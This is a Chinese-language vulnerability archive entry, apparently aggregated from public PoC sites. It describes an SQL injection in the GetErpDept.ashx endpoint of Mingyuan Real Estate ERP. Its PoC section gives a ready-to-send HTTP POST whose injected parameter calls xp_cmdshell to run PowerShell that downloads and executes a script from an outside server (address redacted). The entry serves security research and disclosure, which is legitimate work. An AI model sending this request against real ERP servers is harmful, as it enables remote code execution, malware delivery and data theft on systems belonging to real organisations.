---
title: 明源地产ERP GetErpDept 接口存在SQL注入
cve: ''
severity: 高危
type: SQL注入
vendor: 明源云
product: 明源地产ERP
published: '2023-10-07'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/dde577a9-4c11-4dc8-9425-caa9fae60417
biupoc_url: https://poc.biu.life/ti/mWFr-WtDckQj3YOduQi0jyi5IhB_rs9b-6x613LWiFtscndLfukjIdNyqvn5xWCYhBjBL2pT_5WLwOA72j5ey-HtOEu4dqxc8p18
references:
- https://stack.chaitin.com/poc/detail/3472
- https://cn-sec.com/archives/5119295.html
- https://www.gm7.org/archives/57666
- https://cn-sec.com/archives/4429769.html
- https://www.ddpoc.com/DVB-2023-5280.html
- https://www.gm7.org/archives/86943
- https://www.wlaqsys.com/archives/12410
- https://github.com/ibaiw/2023Hvv/blob/main/%E6%98%8E%E6%BA%90ERP%E5%AD%98%E5%9C%A8SQL%E6%97%B6%E9%97%B4%E7%9B%B2%E6%B3%A8.md
- https://cn-sec.com/archives/2662871.html
---

# 明源地产ERP GetErpDept 接口存在SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mWFr-WtDckQj3YOduQi0jyi5IhB_rs9b-6x613LWiFtscndLfukjIdNyqvn5xWCYhBjBL2pT_5WLwOA72j5ey-HtOEu4dqxc8p18) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：明源地产ERP
- **收录日期**：2023-10-07
- **PoC 状态**：Public

## 描述

明源云ERP是一款由明源云科技有限公司开发的企业管理软件。明源云ERP产品旨在帮助企业实现数字化、智能化的管理，提高企业运营效率和核心竞争力。其中 GetErpDept 接口存在SQL注入漏洞，可导致系统敏感信息泄露。

## PoC

```http
POST /XmjdUI/Handle/GetErpDept.ashx HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 132
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (ZZ; Linux i686; rv:123.0) Gecko/20100101 Firefox/123.0

isCompany=');exec master..xp_cmdshell "sqlps IEX ((new-object net.webclient).downloadstring('http://[REDACTED]/ikAXH'))"--
```

独立文件：[`pocs/2023/2023_明源地产erp-geterpdept-接口存在sql注入.http`](../../pocs/2023/2023_明源地产erp-geterpdept-接口存在sql注入.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/dde577a9-4c11-4dc8-9425-caa9fae60417
- https://stack.chaitin.com/poc/detail/3472
- https://cn-sec.com/archives/5119295.html
- https://www.gm7.org/archives/57666
- https://cn-sec.com/archives/4429769.html
- https://www.ddpoc.com/DVB-2023-5280.html
- https://www.gm7.org/archives/86943
- https://www.wlaqsys.com/archives/12410
- https://github.com/ibaiw/2023Hvv/blob/main/%E6%98%8E%E6%BA%90ERP%E5%AD%98%E5%9C%A8SQL%E6%97%B6%E9%97%B4%E7%9B%B2%E6%B3%A8.md
- https://cn-sec.com/archives/2662871.html
